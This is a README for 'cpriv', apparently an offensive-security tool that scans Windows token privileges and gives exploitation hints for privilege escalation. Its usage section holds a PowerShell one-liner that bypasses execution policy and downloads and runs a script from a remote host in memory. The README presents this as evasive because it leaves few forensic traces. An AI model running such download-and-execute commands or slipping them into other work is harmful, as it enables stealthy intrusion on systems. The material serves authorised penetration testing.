# cpriv: Windows Privilege Escalation Scanner (C & PowerShell) - Focused on Abusing Tokens

## Project Description

`cpriv` is a gadget, with a keen focus on **Abusing Tokens** within Windows environments. It bundles two distinct implementations – a compiled C executable (`cpriv.exe`) and a PowerShell script (`cpriv.ps1`) – to offer maximum flexibility in deployment. Both tools meticulously parse the output of `whoami /priv`, expertly identifying critical token-related privileges (like `SeImpersonatePrivilege`, `SeAssignPrimaryTokenPrivilege`, `SeTcbPrivilege`, `SeCreateTokenPrivilege`) and other potent escalation vectors. Findings are categorized by severity (Critical - **RED** / Potential - **YELLOW**) and accompanied by immediate exploitation hints.

## Features

*   **Dedicated Token Privilege Checks:** Specifically highlights privileges enabling token impersonation and creation.
*   **Dual Implementation:** Offers both a compiled C executable and a PowerShell script.
*   **Automated Privilege Scanning:** Executes `whoami /priv` and analyzes its output for key privileges.
*   **Clear Alerting:** Provides prominent text markers for easy readability in any console environment.
*   **Exploitation Hints:** Delivers concise, actionable tips on how a detected privilege might be leveraged for token abuse or other escalations.

## cpriv.exe (C Version)

This is the compiled binary version, offering robust execution and ANSI color support when run in a compatible terminal (e.g., modern PowerShell, Windows Terminal, or a Linux terminal).

### Advantages
*   **Self-Contained:** A single executable file.
*   **Robust:** Less susceptible to PowerShell execution policy issues (though still needs permission to run external commands).
*   **ANSI Colors:** Supports rich, color-coded output in capable terminals.

### Compilation

To compile `PrivScan.exe`, you'll need a C compiler like GCC (MinGW for Windows is recommended).

```bash
# Using MinGW-w64 (recommended for Windows)
gcc cpriv.c -o cpriv.exe -lws2_32
```
### Usage

Simply execute the compiled PrivScan.exe from your Windows command prompt (CMD), PowerShell, or any shell:
```bash
.\cpriv.exe
```

## cpriv.ps1 (powershell Version)

This is the PowerShell script version, specifically designed for fileless execution

### Advantages

*   **Fileless Execution:** Can be executed directly from memory, leaving minimal forensic traces on disk.
*   **Living Off the Land:**  Leverages built-in Windows capabilities

### Usage
```bash
powershell -ExecutionPolicy Bypass -NoProfile -Command "iex (New-Object Net.Webclient).DownloadString('http://<ip>/cpriv.ps1')"
```

Reference:https://book.hacktricks.wiki/en/windows-hardening/windows-local-privilege-escalation/privilege-escalation-abusing-tokens.html

## Important Notes & Disclaimer

For Educational and Ethical Hacking Purposes ONLY: This tool is intended for security research, ethical hacking, and vulnerability assessment within legally authorized contexts. Do not use this tool on systems for which you do not have explicit permission.

Trust Nothing, Verify Everything: The exploitation hints are general guidance. Actual exploitation requires further research and understanding of the specific environment.